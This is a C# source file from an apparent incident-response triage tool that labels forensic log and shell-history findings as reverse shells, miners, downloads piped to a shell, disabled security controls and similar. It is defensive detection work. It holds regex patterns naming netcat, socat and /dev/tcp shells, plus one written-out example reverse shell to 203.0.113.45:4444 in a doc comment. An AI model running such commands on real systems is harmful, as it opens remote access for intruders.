using System.Text.RegularExpressions;

namespace CsirtTriage.Core.Uac;

/// <summary>
/// Readable titles for UAC findings that are a log line or a command: what the
/// command does first, then the command and who ran it, e.g.
/// "[bash] UID=0 bash -i &gt;&amp; /dev/tcp/203.0.113.45/4444 0&gt;&amp;1" becomes
/// "Reverse shell to 203.0.113.45:4444: bash -i &gt;&amp; /dev/tcp/203.0.113.45/4444 0&gt;&amp;1 (root)".
/// The original line goes to the finding's Detail, so nothing is lost.
/// Covers journal, syslog cron, crontab and shell history findings; the other
/// UAC sources already write a sentence.
/// </summary>
public static class UacTitles
{
    private const int MaxCommand = 140;

    // ── What a command does ──────────────────────────────────────────
    private static readonly Regex DevTcpRx = new(@"/dev/(?:tcp|udp)/(?<h>[^/\s]+)/(?<p>\d+)", RegexOptions.Compiled);
    private static readonly Regex NetcatExecRx = new(
        @"\b(?:nc|ncat|netcat)(?:\.\w+)?\b(?=[^|;&]*\s-(?:e|c)\b)[^|;&]*?\s(?<h>\d{1,3}(?:\.\d{1,3}){3}|[a-z0-9.-]+\.[a-z]{2,})\s+(?<p>\d{1,5})\b",
        RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex OtherReverseShellRx = new(
        @"\bsocat\b.*\bexec:|\bmkfifo\b.*\b(?:nc|ncat|netcat)\b|\bsocket\.socket\b.*\b(?:pty\.spawn|subprocess|os\.dup2)|\bfsockopen\s*\(|TCPSocket\.(?:new|open)",
        RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex Base64DecodeRx = new(@"\bbase64\s+(?:-d|--decode|-D)\b|\bopenssl\s+(?:base64|enc)\s.*-d\b", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex MinerRx = new(
        @"--pool\b|\bstratum\+(?:tcp|ssl)://|\bxmrig\b|\bminerd\b|\bcpuminer\b|\bcryptonight\b|--donate-level\b|\bpool\s+(?<pool>[\w.-]+:\d{2,5})",
        RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex PoolRx = new(@"(?:--pool[\s=]+|-o\s+|stratum\+(?:tcp|ssl)://|\bpool\s+)(?<pool>[\w.-]+:\d{2,5})", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex DownloadRx = new(@"\b(?:wget|curl|fetch|tftp|aria2c)\b", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex UrlRx = new(@"\b(?:https?|ftp)://(?<host>[^/\s:'""]+)[^\s'"")]*", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex OutputToTempRx = new(@"(?:-O|-o|--output(?:-document)?=?|>)\s*['""]?(?<dir>/tmp|/var/tmp|/dev/shm)/", RegexOptions.Compiled);
    private static readonly Regex AccountRx = new(@"\b(?:useradd|adduser|usermod|chpasswd|passwd)\b", RegexOptions.Compiled);
    private static readonly Regex SecurityOffRx = new(
        @"\bsetenforce\s+0\b|\bufw\s+disable\b|\biptables\s+-F\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:auditd|firewalld|apparmor|ufw|falcon\S*|wazuh\S*)|\bservice\s+(?:auditd|firewalld|apparmor)\s+stop\b|\bauditctl\s+-e\s*0\b",
        RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex ChmodTempRx = new(@"\bchmod\s+(?:[+0-7]*x|[0-7]{3,4})\s+['""]?(?<dir>/tmp|/var/tmp|/dev/shm)/", RegexOptions.Compiled);
    private static readonly Regex CopyOutRx = new(@"\b(?:scp|rsync)\b.*?\s(?:[\w.-]+@)?(?<h>\d{1,3}(?:\.\d{1,3}){3}|[a-z][\w.-]*):", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex SshOutRx = new(@"^\s*(?:sudo\s+)?ssh\s+(?:-\S+\s+(?:\S+\s+)?)*(?:[\w.-]+@)?(?<h>\d{1,3}(?:\.\d{1,3}){3}|[a-z][\w.-]*)", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    private static readonly Regex NetcatListenRx = new(@"\b(?:nc|ncat|netcat)\b.*\s-\w*l\w*\b", RegexOptions.Compiled | RegexOptions.IgnoreCase);
    // The program a command runs (first word, or after sudo / sh -c / nohup), in a temp or hidden location
    private static readonly Regex RunFromTempRx = new(
        @"(?:^|[;&|]\s*|\b(?:sudo|nohup|exec|sh\s+-c|bash\s+-c)\s+['""]?)(?<path>(?<dir>/tmp|/var/tmp|/dev/shm)/\S+|/\S*/\.[^/\s]+)",
        RegexOptions.Compiled);

    /// <summary>What a command does, as a title prefix ("Reverse shell to 1.2.3.4:4444"), or null.</summary>
    public static string? Describe(string cmd)
    {
        if (string.IsNullOrWhiteSpace(cmd)) return null;

        var decoded = Base64DecodeRx.IsMatch(cmd) || Indicators.IsPipeToShell(cmd) || ScriptDecoder.MightBeEncoded(cmd) ? Indicators.TryDecodeBase64(cmd) : null;
        if (decoded != null && decoded != cmd && Describe(decoded) is { } inner)
            return (Base64DecodeRx.IsMatch(cmd) ? "Base64-encoded " : "Encoded ") + LowerFirst(inner);

        if (DevTcpRx.Match(cmd) is { Success: true } t) return $"Reverse shell to {t.Groups["h"].Value}:{t.Groups["p"].Value}";
        if (NetcatExecRx.Match(cmd) is { Success: true } n) return $"Reverse shell to {n.Groups["h"].Value}:{n.Groups["p"].Value}";
        if (OtherReverseShellRx.IsMatch(cmd)) return "Reverse shell";
        if (Base64DecodeRx.IsMatch(cmd) && Indicators.IsPipeToShell(cmd)) return "Encoded command piped to a shell";
        if (MinerRx.IsMatch(cmd))
            return PoolRx.Match(cmd) is { Success: true } p ? $"Crypto miner, pool {p.Groups["pool"].Value}" : "Crypto miner";
        if (DownloadRx.IsMatch(cmd) && Indicators.IsPipeToShell(cmd))
            return UrlRx.Match(cmd) is { Success: true } u ? $"Download from {u.Groups["host"].Value} piped to a shell" : "Download piped to a shell";
        if (Indicators.IsAntiForensics(cmd)) return "History or logs wiped";
        if (Indicators.SensitiveFileWritten(cmd) is { } file)
            return file.Contains("sudoers") ? "Sudo rights changed" + (cmd.Contains("NOPASSWD", StringComparison.OrdinalIgnoreCase) ? " (no password)" : "")
                 : file.Contains("authorized_keys") ? "SSH key added"
                 : file.Contains("cron") ? "Cron job written"
                 : $"{file} changed";
        if (SecurityOffRx.IsMatch(cmd)) return "Security control disabled";
        if (DownloadRx.IsMatch(cmd))
        {
            var host = UrlRx.Match(cmd) is { Success: true } u ? u.Groups["host"].Value : null;
            if (OutputToTempRx.Match(cmd) is { Success: true } o) return $"Download to {o.Groups["dir"].Value}" + (host != null ? $" from {host}" : "");
            if (host != null) return $"Download from {host}";
        }
        if (AccountRx.IsMatch(cmd)) return "Account created or changed";
        if (ChmodTempRx.Match(cmd) is { Success: true } c) return $"Made executable in {c.Groups["dir"].Value}";
        if (NetcatListenRx.IsMatch(cmd)) return "Netcat listener";
        if (CopyOutRx.Match(cmd) is { Success: true } cp) return $"Copied to {cp.Groups["h"].Value}";
        if (SshOutRx.Match(cmd) is { Success: true } ssh) return $"SSH to {ssh.Groups["h"].Value}";
        if (RunFromTempRx.Match(cmd) is { Success: true } r)
            return r.Groups["dir"].Success ? $"Program run from {r.Groups["dir"].Value}" : "Hidden program run";
        return null;
    }

    // ── Finding text in, readable title out ─────────────────────────
    // [ident] UID=0 message | CMD: x | EXE: y
    private static readonly Regex JournalRx = new(@"^\[(?<id>[^\]]+)\]\s+(?:UID=(?<uid>\d+)\s+)?(?<msg>.*?)(?:\s+\|\s+CMD:\s*(?<cmd>.*?))?(?:\s+\|\s+EXE:\s*(?<exe>.*))?$", RegexOptions.Compiled);
    private static readonly Regex SudoRx = new(@"^\s*(?<user>[\w.-]+)\s*:.*?\bCOMMAND=(?<cmd>.+)$", RegexOptions.Compiled);
    private static readonly Regex CronMsgRx = new(@"^\((?<user>[^)]+)\)\s*CMD\s*\((?<cmd>.+)\)\s*$", RegexOptions.Compiled);
    // [CRON] user=root CMD: x
    private static readonly Regex SyslogCronRx = new(@"^\[CRON\]\s+user=(?<user>\S+)\s+CMD:\s*(?<cmd>.+)$", RegexOptions.Compiled);
    // [file] user=root schedule=@reboot CMD: x
    private static readonly Regex CrontabRx = new(@"^\[(?<file>[^\]]+)\]\s+user=(?<user>\S+)\s+schedule=(?<sched>.+?)\s+CMD:\s*(?<cmd>.+)$", RegexOptions.Compiled);
    // user=root: x  [reason]
    private static readonly Regex HistoryRx = new(@"^user=(?<user>[^:\s]+):\s*(?<cmd>.+?)$", RegexOptions.Compiled);
    // The bash parser's reason tags: "[anti-forensics]", "[writes /etc/sudoers]", "[piped into shell]"
    private static readonly Regex ReasonTagRx = new(@"\s+\[(?:anti-forensics|writes [^\]]+|piped into shell)\]", RegexOptions.Compiled);
    private static readonly Regex DecodedRx = new(@"\s+→ decoded:.*$", RegexOptions.Compiled);
    private static readonly Regex CountTailRx = new(@"\s*(?:\(x\d+[^)]*\)|x\d+\s*\[[^\]]*\])\s*$", RegexOptions.Compiled);

    private static readonly HashSet<string> HistorySources = new(StringComparer.OrdinalIgnoreCase) { "BASH", "ZSH", "SH" };

    /// <summary>A readable title for a UAC finding, or null to keep the text as it is.</summary>
    public static string? Title(string source, string text)
    {
        if (string.IsNullOrWhiteSpace(text)) return null;
        var t = CountTailRx.Replace(text.Trim(), "");
        try
        {
            return source.ToUpperInvariant() switch
            {
                "JOURNAL" => Journal(t),
                "SYSLOG" or "MESSAGES" => SyslogCron(t),
                "CRONTAB" => Crontab(t),
                var s when HistorySources.Contains(s) => History(t, s),
                _ => null,
            };
        }
        catch (RegexMatchTimeoutException) { return null; }
    }

    private static string? Journal(string t)
    {
        var m = JournalRx.Match(t);
        if (!m.Success) return null;
        var ident = m.Groups["id"].Value;
        var msg = m.Groups["msg"].Value.Trim();
        var cmd = m.Groups["cmd"].Value.Trim();
        var who = m.Groups["uid"].Success ? UserForUid(m.Groups["uid"].Value) : null;

        // sudo: "root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/tmp/.x.sh --install"
        if (ident.Equals("sudo", StringComparison.OrdinalIgnoreCase) && SudoRx.Match(msg) is { Success: true } s)
        {
            var run = s.Groups["cmd"].Value.Trim();
            var what = Describe(run);
            return Format(what != null ? what + " with sudo" : "Command run with sudo", run, s.Groups["user"].Value);
        }
        // cron: "(root) CMD (wget ...)"
        if (ident.StartsWith("CRON", StringComparison.OrdinalIgnoreCase) && CronMsgRx.Match(msg) is { Success: true } c)
        {
            var run = c.Groups["cmd"].Value.Trim();
            var what = Describe(run);
            return Format(what != null ? what + " by a cron job" : "Cron job ran", run, c.Groups["user"].Value);
        }
        // Anything else: the command line first, then the message
        if (cmd.Length > 0 && Describe(cmd) is { } byCmd && !IsBareShell(cmd)) return Format(byCmd, cmd, who);
        if (Describe(msg) is { } byMsg) return Format(byMsg, msg, who);
        return Format($"Suspicious {ident} log entry", msg, who);
    }

    private static string? SyslogCron(string t)
    {
        var m = SyslogCronRx.Match(t);
        if (!m.Success) return null;
        var run = DecodedRx.Replace(m.Groups["cmd"].Value, "").Trim();
        var what = Describe(m.Groups["cmd"].Value);
        return Format(what != null ? what + " by a cron job" : "Cron job ran", run, m.Groups["user"].Value);
    }

    private static string? Crontab(string t)
    {
        var m = CrontabRx.Match(t);
        if (!m.Success) return null;
        var run = DecodedRx.Replace(m.Groups["cmd"].Value, "").Trim();
        var what = Describe(m.Groups["cmd"].Value);
        var when = Schedule(m.Groups["sched"].Value.Trim());
        var title = $"Cron job {when}" + (what != null ? $", {LowerFirst(what)}" : "");
        var file = m.Groups["file"].Value;
        var user = m.Groups["user"].Value;
        return Format(title, run, file.Equals(user, StringComparison.OrdinalIgnoreCase) || file == "crontab" ? user : $"{user}, {file}");
    }

    private static string? History(string t, string source)
    {
        var m = HistoryRx.Match(t);
        if (!m.Success) return null;
        var shell = source.ToLowerInvariant() + " history";
        var run = ReasonTagRx.Replace(DecodedRx.Replace(m.Groups["cmd"].Value, ""), "").Trim();
        if (Regex.Match(run, @"^(?<n>\d+) anti-forensics command") is { Success: true } af)
            return $"History or logs wiped: {af.Groups["n"].Value} command(s) in {shell} clear history or change HISTFILE ({m.Groups["user"].Value})";
        var what = Describe(m.Groups["cmd"].Value) ?? "Command in " + shell;
        return Format(what, run, $"{m.Groups["user"].Value}, {shell}");
    }

    // ── Helpers ──────────────────────────────────────────────────────
    private static string Format(string what, string command, string? who)
    {
        var cmd = Shorten(Regex.Replace(command, @"\s+", " ").Trim(), MaxCommand);
        // The title must not contain " | ": the report splits title and detail there
        cmd = cmd.Replace(" | ", " ¦ ");
        return $"{what}: {cmd}" + (string.IsNullOrEmpty(who) ? "" : $" ({who})");
    }

    private static string Schedule(string s) => s switch
    {
        "@reboot" => "at reboot",
        "@hourly" or "0 * * * *" => "every hour",
        "@daily" or "@midnight" or "0 0 * * *" => "every day",
        "@weekly" => "every week",
        "@monthly" => "every month",
        "* * * * *" => "every minute",
        _ when Regex.Match(s, @"^\*/(?<n>\d+) \* \* \* \*$") is { Success: true } m => $"every {m.Groups["n"].Value} min",
        _ when Regex.Match(s, @"^\d+ \*/(?<n>\d+) \* \* \*$") is { Success: true } h => $"every {h.Groups["n"].Value} h",
        _ when Regex.Match(s, @"^(?<m>\d{1,2}) (?<h>\d{1,2}) \* \* \*$") is { Success: true } d => $"every day at {int.Parse(d.Groups["h"].Value):00}:{int.Parse(d.Groups["m"].Value):00}",
        _ => $"({s})",
    };

    private static string? UserForUid(string uid) => uid == "0" ? "root" : $"UID {uid}";

    private static bool IsBareShell(string cmd) => Regex.IsMatch(cmd.Trim(), @"^(?:/usr)?(?:/bin/)?(?:ba|da|z|k)?sh(?:\s+-i)?$");

    private static string LowerFirst(string s) =>
        s.Length > 1 && char.IsUpper(s[0]) && char.IsLower(s[1]) ? char.ToLowerInvariant(s[0]) + s[1..] : s;

    private static string Shorten(string s, int max) => s.Length <= max ? s : s[..(max - 1)] + "…";
}
